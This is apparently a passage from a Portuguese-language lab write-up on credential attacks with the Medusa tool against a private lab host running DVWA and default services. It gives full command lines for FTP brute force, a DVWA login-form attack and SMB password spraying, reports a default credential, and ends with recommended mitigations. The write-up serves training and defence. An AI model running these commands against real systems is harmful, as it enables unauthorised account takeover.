```

### 2. Força Bruta em FTP (`-M ftp`)
```bash
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M ftp -t 4
```
* **Resultado:** Credencial válida identificada (`User: msfadmin` / `Password: msfadmin`), evidenciando o risco de contas padrão e palavras-passe iguais ao nome de utilizador.

### 3. Automação em Formulário Web – DVWA (`-M http`)
Com o DVWA configurado em nível de segurança **Low**:
```bash
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M http -m PAGE:'/dvwa/login.php' -m FORM:'username=^USER^&password=^PASS^&Login=Login' -m 'FAIL=Login failed' -t 4
```
* **Análise:** A execução demonstrou a importância de configurar corretamente os parâmetros de validação de resposta do módulo HTTP do Medusa (`DIR`, `FORM`, `DENY`/`FAIL`), evitando falsos positivos quando o critério de falha não corresponde ao esperado pelo módulo.

### 4. Password Spraying em SMB (`-M smbnt`)
Teste de palavras-passe comuns contra a lista de utilizadores enumerados, reduzindo o risco de bloqueio imediato de contas:
```bash
medusa -h 192.168.56.102 -U users.txt -p password -M smbnt -t 2
medusa -h 192.168.56.102 -U users.txt -p 123456 -M smbnt -t 2
```

## Medidas de Mitigação Recomendadas
* **Política de senhas fortes:** Eliminar credenciais padrão e exigir complexidade e comprimento mínimos.
* **Limitação de tentativas (*Rate Limiting*) e bloqueio temporário:** Restringir múltiplas tentativas falhas consecutivas por IP ou conta.
* **Autenticação Multifator (MFA):** Adicionar uma segunda camada de verificação para impedir acesso mesmo quando uma palavra-passe é comprometida.
* **CAPTCHA e proteção em formulários web:** Dificultar automações em páginas de início de sessão.
* **Segmentação de rede e desativação de serviços legados:** Desligar serviços desnecessários (como FTP sem encriptação) e limitar o acesso ao SMB apenas a hosts autorizados.
* **Monitorização e alertas:** Registar e alertar sobre picos de falhas de autenticação (tanto força bruta tradicional como *password spraying*).
